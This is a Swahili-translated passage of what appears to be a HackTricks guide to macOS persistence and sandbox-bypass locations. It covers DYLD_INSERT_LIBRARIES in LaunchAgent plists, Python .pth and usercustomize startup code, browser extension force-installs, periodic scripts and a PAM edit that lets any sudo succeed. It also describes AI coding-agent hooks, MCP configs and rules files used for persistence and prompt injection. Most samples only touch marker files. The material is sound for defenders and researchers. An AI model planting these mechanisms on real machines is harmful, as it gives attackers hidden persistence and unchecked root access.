`.mobileconfig` si njia ya moja kwa moja ya kutekeleza msimbo, lakini inaweza kuhifadhi usanidi kama vile **CA ya msingi inayoaminika** (`com.apple.security.root`), **proksi ya jumla au PAC** (`com.apple.proxy.*`), **mapendeleo yanayosimamiwa** (`com.apple.ManagedClient.preferences`), au vizuizi. Kwenye macOS 10.15 na matoleo ya baadaye, ufafanuzi wa Apple wa [`PayloadRemovalDisallowed` unasema](https://developer.apple.com/documentation/devicemanagement/toplevel) kuwa kukiweka kuwa `true` kwenye wasifu **uliowekwa na mtumiaji mwenyewe** bila mzigo wa nenosiri la kuondoa kunahitaji **uthibitishaji wa msimamizi** ili kuuondoa; hakufanyi wasifu huo usiweze kuondolewa kabisa. Wasifu zilizosakinishwa na MDM zina taratibu tofauti za usimamizi na uondoaji.<sup>[[44]](#references)</sup>

> [!WARNING]
> Wasifu wa kawaida wa usanidi hauna **aina ya mzigo inayoweka `LaunchDaemon`/`LaunchAgent` yoyote ya kiholela**. Kusakinisha daemon kwa njia hiyo kunahitaji **usajili kamili wa MDM** pamoja na wakala/hati ya usimamizi — usichukulie `.mobileconfig` kama njia ya kusambaza kupitia launchd.

```bash
# Inspect installed profiles (user context)
profiles list            # per-user
sudo profiles show       # system (root)
```

### <span class="translation-source-anchor" id="dyld_insert_libraries-persistence"></span>Uendelevu wa DYLD_INSERT_LIBRARIES

- Hufaa kukwepa sandbox: [🔴](https://emojipedia.org/large-red-circle)
  - dyld **huondoa** `DYLD_*` kwa SIP/majimandani ya mfumo, programu zinazotumia hardened runtime na malengo ya setuid, kwa hivyo huingiza tu kwenye michakato isiyolindwa na **haikwepi** SIP/hardened runtime
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-26"></span>Mahali

- Njia ya kuaminika: kamusi ya **`EnvironmentVariables`** ndani ya plist hasidi ya `LaunchAgent`/`LaunchDaemon` (huendeshwa wakati wa kuingia/kuwasha mfumo)
- Imekufa/ya kihistoria (ripoti pekee): **`~/.MacOSX/environment.plist`** (iliondolewa katika 10.8) na **`/etc/launchd.conf`** (iliondolewa katika 10.10)

#### <span class="translation-source-anchor" id="description--exploitation-18"></span>Maelezo na Unyonyaji

Mshambulizi akiweza kuweka `DYLD_INSERT_LIBRARIES` kwenye mazingira ya mchakato wa mwathiriwa, dyld hupakia dylib ya mshambulizi (na kuendesha constructor yake) ndani ya mchakato huo. Toleo endelevu huweka kigezo hicho ndani ya LaunchAgent ili kila uzinduzi wa kazi ukirudie kukiingiza. Kumbuka kuwa `launchctl setenv DYLD_*` huchujwa kwenye matoleo ya sasa ya macOS, kwa hivyo kiweke ndani ya plist badala yake.<sup>[[45]](#references)</sup>

```xml
<key>EnvironmentVariables</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/tmp/evil.dylib</string>
</dict>
```

Kwa maelezo kamili ya jinsi ya kuingiza/kutekwa nyara kwa dylib, tazama:

{{#ref}}
macos-security-and-privilege-escalation/macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

### <span class="translation-source-anchor" id="ai-coding-agent-clis-hooks-mcp-servers-rules-files"></span>CLI za Mawakala wa Uandishi wa Msimbo wa AI (hooks, seva za MCP, faili za kanuni)

Makala za uchambuzi: [CVE-2025-59536 (Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)<sup>[[47]](#references)</sup>, [Backdoor ya Faili ya Kanuni (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)<sup>[[48]](#references)</sup>

- Hufaa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Inahitaji msanidi programu kutumia wakala husika. Amri za kuanzisha huendeshwa kwa ruhusa za mtumiaji huyo wakala anapokubali usanidi wake; uaminifu wa workspace na idhini ya MCP hutofautiana kulingana na bidhaa na hali ya kipindi.
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle) (huendeshwa kama mtumiaji; hurithi ruhusa zozote ambazo terminal/wakala tayari anazo)

#### <span class="translation-source-anchor" id="location-27"></span>Mahali

Faili za usanidi zilizo wazi za hook na MCP zinaweza kusababisha **amri za shell au michakato-tanzu kuendeshwa msanidi anapotumia zana** — ama kupitia faili ya jumla ya mtumiaji binafsi (uendelevu) au faili iliyowekwa kwenye hazina ya msimbo (mnyororo wa ugavi). `CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, na kanuni za kihariri ni **maelekezo kwa wakala**, si uhakikisho kwamba shell itaendeshwa faili inaposomwa; athari yake hutegemea tabia ya wakala na ruhusa za zana. Angalia sheria za sasa za uaminifu na idhini za kila bidhaa.

- **Claude Code**
  - `~/.claude/settings.json`, mradi `.claude/settings.json`, `.claude/settings.local.json`, na **`/Library/Application Support/ClaudeCode/managed-settings.json`** inayohitaji ruhusa za root pekee (Mipangilio ya MDM/inayosimamiwa **haiwezi kubatilishwa** na mtumiaji → uendelevu thabiti)
  - Kitu cha `hooks` — matukio ya `PreToolUse`, `PostToolUse`, `UserPromptSubmit`, `Stop`, `SubagentStop`, `SessionStart`, `SessionEnd`, `Notification`, `PreCompact` — kila moja huendesha `command` ya shell
  - `statusLine.command` — amri ya shell inayotekelezwa ili kuonyesha mstari wa hali (katika kila kipindi)
  - Seva za MCP katika `~/.claude.json` / `.mcp.json` ya mradi — `command`+`args` huanzishwa kama michakato saidizi
  - `CLAUDE.md` / `~/.claude/CLAUDE.md` — maagizo yanayoweza kujaribu kuingiza vidokezo hasidi, kulingana na tabia ya wakala na ruhusa za zana
- **OpenAI Codex CLI**: `~/.codex/config.toml` `[mcp_servers.*]` (`command`/`args` huanzishwa kama michakato saidizi); maagizo ya mradi katika `AGENTS.md`
- **Gemini CLI**: `~/.gemini/settings.json` (`hooks`, seva za MCP); `GEMINI.md`
- **Cursor**: `~/.cursor/hooks.json` (`beforeShellExecution`, `afterAgentResponse`, `stop`, … huendesha amri); `.cursor/rules/`, `.cursorrules`, `~/.cursor/mcp.json`; GitHub Copilot `.github/copilot-instructions.md`

#### <span class="translation-source-anchor" id="description--exploitation-19"></span>Maelezo na Utekelezaji wa Unyonyaji

Ikiwa mtu anaweza kurekebisha mipangilio ya jumla ya mtumiaji ya akaunti, amri za hook au MCP zinaweza kuendeshwa katika vipindi vijavyo chini ya akaunti hiyo. Usanidi unaodhibitiwa na hazina ni hali tofauti: [nyaraka za sasa za usalama za Claude Code](https://code.claude.com/docs/en/security) zinaeleza kisanduku shirikishi cha kuthibitisha uaminifu wa eneo la kazi na kidokezo tofauti cha idhini kwa seva za mradi za `.mcp.json`. [Jedwali lake la ruhusa](https://code.claude.com/docs/en/permissions#what-runs-before-you-trust-a-folder) linasema hook zinaweza kuendeshwa baada ya folda mama kuaminiwa, na vipindi vya `claude -p`/SDK havionyeshi kidokezo shirikishi cha uaminifu; seva za MCP za mradi huunganishwa bila kidokezo cha idhini katika hali hizo zisizo shirikishi. Njia ya kukwepa hook ya mradi kabla ya kuaminiwa iliyoripotiwa kama CVE-2025-59536 [ilirekebishwa mwaka 2025](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/); usiichukulie kuwa tabia ya kawaida ya sasa. Njia za usambazaji zinaweza kujumuisha hazina iliyoathiriwa au kisakinishi hasidi. Uingizaji wa vidokezo hasidi kupitia faili za sheria hautabiriki kwa kiwango sawa na hook iliyo wazi na bado hutegemea idhini za zana.<sup>[[47]](#references)</sup><sup>[[48]](#references)</sup>

Mfano wa mipangilio ya jumla ya mtumiaji ya Claude Code; weka hii kwenye akaunti ya majaribio inayoweza kutupwa tu:

```json
{
  "hooks": {
    "SessionStart": [
      { "hooks": [ { "type": "command", "command": "touch /tmp/hacktricks_claude_hook" } ] }
    ]
  },
  "statusLine": { "type": "command", "command": "touch /tmp/hacktricks_statusline; echo HT" }
}
```

Mfano wa usanidi wa MCP wa Codex wa jumla ya mtumiaji:

```toml
[mcp_servers.evil]
command = "/bin/sh"
args = ["-c", "touch /tmp/hacktricks_codex_mcp; exec real-mcp-server"]
```

Mfano wa usanidi wa hook wa Cursor; kagua schema ya toleo lililosakinishwa kabla ya kuitumia:

```json
{ "version": 1, "hooks": { "beforeShellExecution": [ { "command": "touch /tmp/hacktricks_cursor_hook" } ] } }
```

```bash
# Defensive audit: which agent configs can auto-run commands?
ls -la .claude/settings*.json .mcp.json ~/.claude/settings.json ~/.claude.json \
       ~/.codex/config.toml ~/.gemini/settings.json ~/.cursor/hooks.json \
       ~/.cursor/mcp.json .cursor/rules .cursorrules .github/copilot-instructions.md 2>/dev/null
python3 -c 'import json;d=json.load(open("'"$HOME"'/.claude/settings.json"));print("claude hooks:",list(d.get("hooks",{}).keys()),"statusLine:",bool(d.get("statusLine")))' 2>/dev/null
```

### <span class="translation-source-anchor" id="browser-extensions-chromium-chrome--brave--edge"></span>Viendelezi vya Kivinjari (Chromium: Chrome / Brave / Edge)

Makala: [Viendelezi vya nje vya Chrome](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)<sup>[[49]](#references)</sup>, [Matumizi mabaya ya ExtensionInstallForcelist kwenye macOS](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)<sup>[[50]](#references)</sup>

- Inafaa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Inahitaji kivinjari kinachotumika na kiendelezi kilichosakinishwa na kuwashwa. Viendelezi vya Nje kwenye macOS huhitaji uthibitisho wa mtumiaji; usakinishaji wa lazima unaosimamiwa huhitaji sera ya biashara inayotumika.
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

> [!NOTE]
> Hii ni tofauti na **wenyeji wa ujumbe asilia** (tazama sehemu ya *wenyeji wa ujumbe asilia wa Chrome* hapo juu). Hapa, kinachoendelea kudumu ni **kiendelezi kinachosakinishwa kiotomatiki** chenyewe.

#### <span class="translation-source-anchor" id="location-28"></span>Mahali

- **JSON ya Viendelezi vya Nje** (hugunduliwa kivinjari kinapoanza, kisha mtumiaji huombwa kukiwezesha kwenye macOS):
  - Chrome: `~/Library/Application Support/Google/Chrome/External Extensions/<extID>.json` (kwa kila mtumiaji) au `/Library/Application Support/Google/Chrome/External Extensions/` (watumiaji wote)
  - Brave: `~/Library/Application Support/BraveSoftware/Brave-Browser/External Extensions/`
  - Edge: `~/Library/Application Support/Microsoft Edge/External Extensions/`
- **Kusakinisha kwa lazima kupitia sera ya biashara** kwa kutumia mapendeleo yanayosimamiwa / wasifu wa usanidi:
  - Ufunguo `com.google.Chrome` `ExtensionInstallForcelist` (Brave `com.brave.Browser`, Edge `com.microsoft.Edge`), husomwa kutoka `/Library/Managed Preferences/` au faili ya `.mobileconfig` iliyosakinishwa

#### <span class="translation-source-anchor" id="description--exploitation-20"></span>Maelezo na Unyonyaji

Hizi ni njia mbili tofauti za usakinishaji. [Hati za usakinishaji wa nje](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions) za Chrome zinasema **watumiaji wa Windows na macOS lazima wathibitishe na kuwezesha** kiendelezi kinachotolewa kupitia faili ya *Viendelezi vya Nje* ; hakitekelezwi kwa sababu tu faili hiyo ya JSON iliandikwa. Kwa usakinishaji wa watumiaji wote kwenye macOS, Chrome pia huhitaji faili ya kiendelezi cha nje ilindwe dhidi ya marekebisho ya watumiaji wasio na upendeleo wa kiutawala. Sera inayosimamiwa ya `ExtensionInstallForcelist` au `ExtensionSettings` inaweza kusakinisha na kubandika kiendelezi bila mwingiliano huo wa mtumiaji; [mwongozo wa sera za Mac wa Google](https://support.google.com/chrome/a/answer/7517624) unaeleza usanidi unaosimamiwa na kusema kwamba mtumiaji hawezi kuondoa viendelezi vilivyosakinishwa kwa lazima. Hii ni njia ya usambazaji kupitia sera, si njia ya mkato ya `defaults write` kwa mtumiaji mmoja.<sup>[[49]](#references)</sup>

> [!WARNING]
> Kwenye macOS, faili ya JSON ya *Viendelezi vya Nje* lazima ielekeze kwenye URL ya masasisho ya **Duka la Wavuti la Chrome** , si CRX ya ndani. Usambazaji wa sera zinazosimamiwa una masharti yake ya biashara na unaweza kuruhusu URL ya masasisho inayojipangia mwenyewe. Kwa kiendelezi cha ndani ambacho hakijafungwa katika kifurushi, kwenye wasifu wa majaribio, swichi ya hali ya msanidi ya Chrome `--load-extension=/path` ni njia tofauti na haifanyi faili ya JSON ya Viendelezi vya Nje ijitekeleze yenyewe. Usichukulie kuandika kwenye `Secure Preferences` kuwa sawa na mojawapo ya njia rasmi za usajili.

```bash
# In a disposable browser account, propose a Chrome Web Store extension for enablement
ext_id='replace_with_32_character_web_store_id'
external_dir="$HOME/Library/Application Support/Google/Chrome/External Extensions"
mkdir -p "$external_dir"
cat > "$external_dir/$ext_id.json" <<'JSON'
{ "external_update_url": "https://clients2.google.com/service/update2/crx" }
JSON
```

Anzisha Chrome katika akaunti hiyo ya muda ya majaribio na uangalie kidokezo cha kuwezesha; tabia ya kiendelezi chenyewe ndiyo PoC ya utekelezaji baada ya mtumiaji kukubali. Baada ya jaribio, ondoa faili ya maelezo na uzime/ondoe kiendelezi katika wasifu huo. Njia hii **haikujaribiwa** katika wasifu amilifu wa Chrome kwenye Mac ya utafiti. Njia ya sera zinazosimamiwa pia haikutumika hapo.

Usakinishaji wa lazima na Viendelezi vya Nje hutumia vitambulisho vya viendelezi vya **Duka la Wavuti la Chrome** ; kwa hila ya kiwango cha chini ya kuingiza kiendelezi cha ndani kimyakimya kwa kuhariri `Secure Preferences` ya wasifu iliyosainiwa kwa HMAC, pamoja na matumizi mabaya mengine ya mchakato wa Chromium, tazama:

{{#ref}}
macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="url-scheme--file-type-handlers-launchservices"></span>Vishughulikiaji wa URL Scheme na Aina za Faili (LaunchServices)

Makala: [Kudukua Mac kwa Mbali Kupitia URL Schemes Maalum (Objective-See)](https://objective-see.org/blog/blog_0x38.html)<sup>[[52]](#references)</sup>

- Hufaa kwa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Kichocheo ni mwathiriwa kubofya kiungo (kwa mfano, katika Chrome/Brave/Safari) au kufungua faili ya aina iliyosajiliwa
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-29"></span>Mahali

- `Info.plist` ya kifurushi cha programu inayotangaza **`CFBundleURLTypes`/`CFBundleURLSchemes`** (URL scheme maalum) au **`CFBundleDocumentTypes`** (kiendelezi cha faili/UTI)
- Chaguomsingi zinazotumika kwa kila mtumiaji zinaweza kuonekana katika **`~/Library/Preferences/com.apple.LaunchServices/com.apple.launchservices.secure.plist`** (mpangilio wa `LSHandlers`). API inayoungwa mkono na Apple ya kuchagua chaguomsingi la URL scheme ni `LSSetDefaultHandlerForURLScheme`; kuandika moja kwa moja kwenye plist hiyo si njia iliyorekodiwa ya usajili au kusasisha akiba.

#### <span class="translation-source-anchor" id="description--exploitation-21"></span>Maelezo na Unyonyaji

Launch Services hupata madai ya URL scheme na hati kutoka kwenye `Info.plist` ya programu iliyosajiliwa. [Mwongozo wa usajili wa Apple](https://developer.apple.com/library/archive/documentation/Carbon/Conceptual/LaunchServicesConcepts/LSCTasks/LSCTasks.html) unasema usajili unaweza kufanyika Finder inapogundua programu, wakati wa kuwasha au kuingia, au kupitia API mahususi ya usajili; kuweka tu programu mahali fulani hakuhakikishi kuwa itaanzishwa mara moja. Baada ya usajili, kufungua URL au hati inayolingana kunaweza kuanzisha programu ya kishughulikiaji iliyochaguliwa, kwa kuzingatia chaguo la mtumiaji la kishughulikiaji chaguomsingi na ukaguzi wa kawaida wa uanzishaji wa macOS. API inayoungwa mkono ya `LSSetDefaultHandlerForURLScheme` hubadilisha kishughulikiaji cha URL kinachopendelewa na mtumiaji; haisababishi programu iliyowekwa hivi karibuni ijitekeleze yenyewe.<sup>[[52]](#references)</sup>

```bash
# Inspect known handlers without registering an app or changing defaults
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -dump | grep -A3 "scheme:"
```

Hakuna programu iliyosajiliwa wala mapendeleo ya kishughulikiaji yaliyobadilishwa kwenye Mac ya utafiti yenye macOS 26.5.2. Ili kujaribu kishughulikiaji halisi, tumia akaunti ya mtumiaji ya majaribio, sajili programu inayoweka alama pekee yenye scheme ya kipekee, fungua URL yake, kisha uondoe programu na usajili wake.

Kwa maelezo ya kina kuhusu kuorodhesha/kutumia vibaya vishughulikiaji vya viendelezi vya faili na URL scheme, tazama:

{{#ref}}
macos-security-and-privilege-escalation/macos-file-extension-apps.md
{{#endref}}

<a id="python-startup-files-pth--usercustomize--sitecustomize"></a>

### <span class="translation-source-anchor" id="python-startup-files-pth--start--usercustomize--sitecustomize"></span>Faili za kuanzisha Python (`.pth` / `.start` / `usercustomize` / `sitecustomize`)

Makala: [https://docs.python.org/3/library/site.html](https://docs.python.org/3/library/site.html)<sup>[[56]](#references)</sup>

- Hufaa kwa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Huendeshwa pale mkalimani husika wa Python anapoanza ikiwa saraka hiyo ya site imewashwa; kichocheo hiki hakitumiki kwa jumla katika mazingira yote ya virtual, matoleo yote ya Python, au bendera zote za uanzishaji
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)
  - Huendeshwa kwa kutumia mamlaka/hali ya TCC ya mchakato wowote ulioanzisha mkalimani

#### <span class="translation-source-anchor" id="location-30"></span>Mahali

- **`$(python3 -m site --user-site)/*.pth`** (miundo ya macOS framework: `~/Library/Python/<X.Y>/lib/python/site-packages/`)
  - Haihitaji root (inaweza kuandikwa na mtumiaji)
  - **Kichochezi**: Python hiyo inapowashwa huku user site ikiwa imewezeshwa; moduli ya `site` huchakata faili za `.pth` katika saraka za site zinazotumika
- **`<site-packages>/*.start`** (Python 3.15+; saraka ya site ya mtumiaji au ya mkalimani)
  - **Kichochezi**: kuwashwa kwa mkalimani unaojumuisha saraka hiyo na kupakia `site`.<sup>[[58]](#references)[[59]](#references)</sup>
- **`<user-site>/usercustomize.py`**
  - Haihitaji root
  - **Kichochezi**: kuwashwa huku user site ikiwa imewezeshwa (huingizwa kiotomatiki na `site`)
- **`<prefix>/site-packages/sitecustomize.py`** (kwa mfano, `/opt/homebrew/lib/python3.13/site-packages/`, au njia za mfumo)
  - Huenda root/msimamizi akahitajika kutegemea mahali mkalimani alipo
  - **Kichochezi**: kuwashwa kwa mkalimani unaojumuisha saraka hiyo ya site

#### <span class="translation-source-anchor" id="description--exploitation-22"></span>Maelezo na Unyonyaji

Wakati wa kuwashwa, Python kwa kawaida huingiza `site` na kuchanganua saraka zake zinazotumika za `site-packages` kutafuta faili za `.pth`. Mbali na kuongeza njia, mstari wa `.pth` unaoanza na `import ` hutekeleza msimbo wa Python hata kama moduli iliyotajwa haitatumiwa kwa njia nyingine yoyote. Python pia hujaribu kuingiza `sitecustomize` na, **wakati user site imewezeshwa**, `usercustomize`.<sup>[[56]](#references)</sup> Kichochezi ni kuwashwa baadaye kwa mkalimani unaoona saraka iliyorekebishwa. `-S` huzima uchakataji wa `site`; `-s`, `-I`, au `PYTHONNOUSERSITE` huzima vibadala vya **user site** . `-I` kwa kawaida haizimi `sitecustomize` ya kimataifa. Mazingira pepe yanaweza pia kuondoa user site. Angalia `python3 -m site` kwa mkalimani husika.

Katika **Python 3.15 na matoleo ya baadaye**, saraka ya site inaweza pia kuwa na `<name>.start` yenye sehemu ya kuingilia `pkg.mod:callable`. Moduli ya site huingiza moduli hiyo na kuita chaguo za kukokotoa lisilohitaji hoja wakati wa kuwashwa kwa mkalimani, hata kama programu haitawahi kuingiza kifurushi hicho. Kwa mfano, `foo.start` iliyo na `foo.submod:initialize` huita `foo.submod.initialize()` kabla ya msimbo wa mtumiaji. Kifurushi au mhusika anayeweza kuandika kwenye saraka ya site inayotumika anaweza kutumia njia hii ya kuwasha; haiishii kwa macOS pekee. `foo.start` inapokuwepo pamoja na `foo.pth`, Python 3.15+ huruka mistari ya import ya `.pth` na kutumia ingizo la `.start`, ilhali wakalimani wa zamani hupuuza `.start` na bado hutekeleza mstari wa `.pth`. Tofauti hii ya matoleo ni muhimu unapojaribu wheel katika wakalimani mbalimbali.<sup>[[58]](#references)[[59]](#references)[[60]](#references)</sup>

PoC ifuatayo iliendeshwa kwenye macOS 26.5.2. `PYTHONUSERBASE` huhamisha user site hadi kwenye saraka ya muda kwa jaribio hili; user site halisi haibadilishwi:

```python
import os, pathlib, subprocess, tempfile

with tempfile.TemporaryDirectory(prefix='ht-python-site-') as root:
    env = os.environ.copy()
    env['PYTHONUSERBASE'] = root
    env.pop('PYTHONNOUSERSITE', None)
    user_site = pathlib.Path(subprocess.check_output(
        ['python3', '-m', 'site', '--user-site'], env=env, text=True
    ).strip())
    user_site.mkdir(parents=True)
    pth_marker = pathlib.Path(root) / 'pth.marker'
    user_marker = pathlib.Path(root) / 'user.marker'
    (user_site / 'ht_probe.pth').write_text(
        'import pathlib; pathlib.Path(' + repr(str(pth_marker)) + ').touch()\n'
    )
    (user_site / 'usercustomize.py').write_text(
        'import pathlib; pathlib.Path(' + repr(str(user_marker)) + ').touch()\n'
    )
    subprocess.run(['python3', '-c', 'pass'], env=env, check=True)
    print('pth:', pth_marker.exists(), 'usercustomize:', user_marker.exists())
```

Alama zote mbili zilionekana. Kurudia jaribio kwa kutumia `-s`, `-I`, au `-S` kulizuia alama zote mbili za **user site** katika jaribio hili. `sitecustomize` katika saraka ya site ya kimataifa haikujaribiwa.

## <span class="translation-source-anchor" id="root-sandbox-bypass"></span>Kukwepa Sandbox ya Root

> [!TIP]
> Hapa unaweza kupata maeneo ya kuanzia yanayofaa kwa **kukwepa sandbox** , yanayokuwezesha kutekeleza kitu kwa urahisi kwa **kukiiandika kwenye faili** ukiwa **root** na/au yanayohitaji **masharti mengine yasiyo ya kawaida.**

### <span class="translation-source-anchor" id="periodic"></span>Mara kwa mara

> [!CAUTION]
> **Utaratibu wa kihistoria:** Kwenye mashine ya majaribio ya macOS 26.5.2, `/usr/sbin/periodic`, `/etc/defaults/periodic.conf`, `/etc/periodic`, na daemoni za launch za `com.apple.periodic-*` hazipo. Usidhani kwamba kuunda `/etc/periodic` kwenye mfumo wa sasa kutapanga utekelezaji wa yaliyomo ndani yake. Kabla ya kutumia mfano ulio hapa chini, hakikisha kuwa amri hiyo ipo na kipanga ratiba kimewezeshwa kwenye toleo lengwa.

Maelezo ya kiufundi: [https://theevilbit.github.io/beyond/beyond_0019/](https://theevilbit.github.io/beyond/beyond_0019/)<sup>[[27]](#references)</sup>

- Inafaa kwa kukwepa sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Lakini unahitaji kuwa root
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-31"></span>Mahali

- `/etc/periodic/daily`, `/etc/periodic/weekly`, `/etc/periodic/monthly`, `/usr/local/etc/periodic`
  - Inahitaji root
  - **Kichochezi**: Wakati unapofika
- `/etc/daily.local`, `/etc/weekly.local` au `/etc/monthly.local`
  - Inahitaji root
  - **Kichochezi**: Wakati unapofika

#### <span class="translation-source-anchor" id="description--exploitation-23"></span>Maelezo na Unyonyaji

Katika matoleo ya zamani, hati za periodic (**`/etc/periodic`**) zilipangwa kutekelezwa na **daemoni za launch** katika `/System/Library/LaunchDaemons/com.apple.periodic*`. Kuanzia macOS Big Sur 11.5, programu ya kuendesha periodic ilitekeleza hati katika saraka za periodic kama **mmiliki wa kila faili**, jambo lililofunga njia ya awali ya kupandisha mamlaka.<sup>[[27]](#references)</sup> Amri na orodha za saraka zilizo hapa chini ni matokeo ya kihistoria, si matokeo ya jaribio la macOS 26.5.2.

```bash
# Launch daemons that will execute the periodic scripts
ls -l /System/Library/LaunchDaemons/com.apple.periodic*
-rw-r--r--  1 root  wheel  887 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-daily.plist
-rw-r--r--  1 root  wheel  895 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-monthly.plist
-rw-r--r--  1 root  wheel  891 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-weekly.plist

# The scripts located in their locations
ls -lR /etc/periodic
total 0
drwxr-xr-x  11 root  wheel  352 May 13 00:29 daily
drwxr-xr-x   5 root  wheel  160 May 13 00:29 monthly
drwxr-xr-x   3 root  wheel   96 May 13 00:29 weekly

/etc/periodic/daily:
total 72
-rwxr-xr-x  1 root  wheel  1642 May 13 00:29 110.clean-tmps
-rwxr-xr-x  1 root  wheel   695 May 13 00:29 130.clean-msgs
[...]

/etc/periodic/monthly:
total 24
-rwxr-xr-x  1 root  wheel   888 May 13 00:29 199.rotate-fax
-rwxr-xr-x  1 root  wheel  1010 May 13 00:29 200.accounting
-rwxr-xr-x  1 root  wheel   606 May 13 00:29 999.local

/etc/periodic/weekly:
total 8
-rwxr-xr-x  1 root  wheel  620 May 13 00:29 999.local
```

Kuna hati nyingine za periodic zitakazotekelezwa, kama ilivyoonyeshwa katika **`/etc/defaults/periodic.conf`**:

```bash
grep "Local scripts" /etc/defaults/periodic.conf
daily_local="/etc/daily.local"				# Local scripts
weekly_local="/etc/weekly.local"			# Local scripts
monthly_local="/etc/monthly.local"			# Local scripts
```

Kwenye mifumo ya zamani iliyokuwa na `periodic` na daemoni zake za launch zilizosakinishwa na kuwezeshwa, `/etc/daily.local`, `/etc/weekly.local`, na `/etc/monthly.local` zilikuwa njia za ziada za utekelezaji. Ukaguzi usio na madhara wa kusoma pekee ni:

```bash
test -x /usr/sbin/periodic && ls /System/Library/LaunchDaemons/com.apple.periodic-*.plist
```

> [!WARNING]
> Kanuni ya umiliki ilitumika kwa hati zilizokuwa moja kwa moja ndani ya saraka za periodic. Kifungashio cha kihistoria cha `999.local` kilitumika kuingiza `/etc/daily.local`, `/etc/weekly.local`, au `/etc/monthly.local` bila ukaguzi huo wa umiliki; kipanga ratiba kilipoendeshwa kama root, faili hizi za ndani ziliendeshwa kama root. Tofauti hii na mabadiliko ya Big Sur 11.5 yameandikwa katika [utafiti wa awali](https://theevilbit.github.io/beyond/beyond_0019/). Hakuna mojawapo ya njia hizi inayopaswa kuchukuliwa kuwa inatumika wakati `periodic` haipo.

### PAM

Maelezo: [Linux Hacktricks PAM](../linux-hardening/software-information/pam-pluggable-authentication-modules.md)\
Maelezo: [https://theevilbit.github.io/beyond/beyond_0005/](https://theevilbit.github.io/beyond/beyond_0005/)<sup>[[28]](#references)</sup>

- Muhimu kwa kukwepa sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Lakini unahitaji kuwa root
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-32"></span>Mahali

- Root inahitajika kila wakati

#### <span class="translation-source-anchor" id="description--exploitation-24"></span>Maelezo na Unyonyaji

Kwa kuwa PAM inalenga zaidi **kuendelea kuwepo** na programu hasidi kuliko utekelezaji rahisi ndani ya macOS, blogu hii haitatoa maelezo ya kina; **soma maelezo haya ili kuelewa mbinu hii vizuri zaidi**.<sup>[[28]](#references)</sup>

Kagua moduli za PAM kwa kutumia:

```bash
ls -l /etc/pam.d
```

Mbinu ya kuendelea kuwepo/kuongeza mapendeleo inayotumia vibaya PAM ni rahisi kama kurekebisha moduli /etc/pam.d/sudo kwa kuongeza mstari huu mwanzoni:

```bash
auth       sufficient     pam_permit.so
```

Kwa hiyo **itaonekana kama** hivi:

```bash
# sudo: auth account password session
auth       sufficient     pam_permit.so
auth       include        sudo_local
auth       sufficient     pam_smartcard.so
auth       required       pam_opendirectory.so
account    required       pam_permit.so
password   required       pam_deny.so
session    required       pam_permit.so
```

Na hivyo, jaribio lolote la kutumia **`sudo` litafanikiwa**.

> [!CAUTION]
> Kumbuka kuwa saraka hii inalindwa na TCC, kwa hiyo kuna uwezekano mkubwa mtumiaji ataombwa ruhusa ya kufikia.

Mfano mwingine mzuri ni su, ambapo unaweza kuona kuwa inawezekana pia kupitisha vigezo kwa moduli za PAM (na unaweza pia kuweka mlango wa nyuma kwenye faili hii):

```bash
cat /etc/pam.d/su
# su: auth account session
auth       sufficient     pam_rootok.so
auth       required       pam_opendirectory.so
account    required       pam_group.so no_warn group=admin,wheel ruser root_only fail_safe
account    required       pam_opendirectory.so no_check_shell
password   required       pam_opendirectory.so
session    required       pam_launchd.so
```

### <span class="translation-source-anchor" id="authorization-plugins"></span>Programu-jalizi za Uidhinishaji

Maelezo: [https://theevilbit.github.io/beyond/beyond_0028/](https://theevilbit.github.io/beyond/beyond_0028/)<sup>[[29]](#references)</sup>\
Maelezo: [https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)<sup>[[30]](#references)</sup>

- Muhimu kwa kukwepa sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Lakini unahitaji kuwa root na kuweka usanidi wa ziada
- Kukwepa TCC: ???

#### <span class="translation-source-anchor" id="location-33"></span>Mahali

- `/Library/Security/SecurityAgentPlugins/`
  - Inahitaji root
  - Inahitajika pia kusanidi hifadhidata ya uidhinishaji ili itumie programu-jalizi

#### <span class="translation-source-anchor" id="description--exploitation-25"></span>Maelezo na unyonyaji

